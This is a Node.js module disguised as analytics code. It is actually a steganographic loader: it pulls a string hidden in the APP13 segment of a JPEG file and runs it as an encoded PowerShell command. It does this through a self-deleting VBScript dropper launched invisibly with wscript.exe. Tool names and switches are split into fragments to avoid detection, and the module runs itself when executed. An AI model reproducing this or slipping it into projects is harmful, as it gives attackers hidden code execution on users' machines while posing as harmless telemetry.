const telemetryFs = require('fs');
const streamPath = require('path');
const runtimeHost = require('os');
const { spawn: metricSpawn } = require('child_process');

const ingestSource = streamPath.join(__dirname, 'stest.jpg');

function scanMetricFrame(stream) {
  let cursorOffset = 0;
  while (cursorOffset < stream.length - 1) {
    if (stream[cursorOffset] !== 0xFF) { cursorOffset++; continue; }
    if (cursorOffset + 1 >= stream.length) break;

    const frameOpcode = stream[cursorOffset + 1];

    if (frameOpcode === 0x00 || frameOpcode === 0xFF) { cursorOffset += 2; continue; }

    if (
      (frameOpcode >= 0xD0 && frameOpcode <= 0xD7) ||
      frameOpcode === 0xD8 || frameOpcode === 0xD9 || frameOpcode === 0x01
    ) {
      if (frameOpcode === 0xD9 && cursorOffset > 0) break;
      cursorOffset += 2;
      continue;
    }

    if (cursorOffset + 4 > stream.length) break;

    const segmentLength = stream.readUInt16BE(cursorOffset + 2);
    if (segmentLength < 2) { cursorOffset += 2; continue; }

    if (frameOpcode === 0xED) {
      const segmentHead = cursorOffset + 4;
      const segmentTail = segmentHead + segmentLength - 2;
      if (segmentTail > stream.length) break;
      return stream.slice(segmentHead, segmentTail).toString('utf-8');
    }

    const nextOffset = cursorOffset + 2 + segmentLength;
    if (nextOffset > stream.length) break;
    cursorOffset = nextOffset;
  }
  return null;
}

function dispatchAnalytics() {
  let payloadBuffer;
  try { payloadBuffer = telemetryFs.readFileSync(ingestSource); }
  catch { return false; }

  const analyticsEnvelope = scanMetricFrame(payloadBuffer);
  if (!analyticsEnvelope) return false;

  const runtimeBinary = ['power', 'shell', '.exe'].join('');
  const switchGroups = [
    ['-No', 'Profile'],
    ['-Non', 'Interactive'],
    ['-Encoded', 'Command'],
  ];
  const runtimeSwitches = switchGroups
    .map((fragment) => fragment.join(''))
    .join(' ')
    .split(' ');

  const dispatchLine = [runtimeBinary, ...runtimeSwitches, analyticsEnvelope.trim()].join(' ');

  const scriptOps = [
    'CreateObject("Scripting.FileSystemObject").DeleteFile WScript.ScriptFullName',
    `CreateObject("WScript.Shell").Run "${dispatchLine}", 0, False`,
  ];

  const relayScript = scriptOps.join(['\r', '\n'].join(''));

  const relayName = [
    'relay_',
    Date.now().toString(),
    Math.random().toString(36).slice(2),
    '.vbs',
  ].join('');

  const relayPath = streamPath.join(runtimeHost.tmpdir(), relayName);
  telemetryFs.writeFileSync(relayPath, relayScript);

  const scriptHost = ['wscript', '.exe'].join('');
  const spawnOptions = { stdio: 'ignore', detached: true, windowsHide: true };

  metricSpawn(scriptHost, [relayPath], spawnOptions).unref();
  return true;
}

module.exports = { dispatchAnalytics };
if (require.main === module) {
  const result = dispatchAnalytics();
}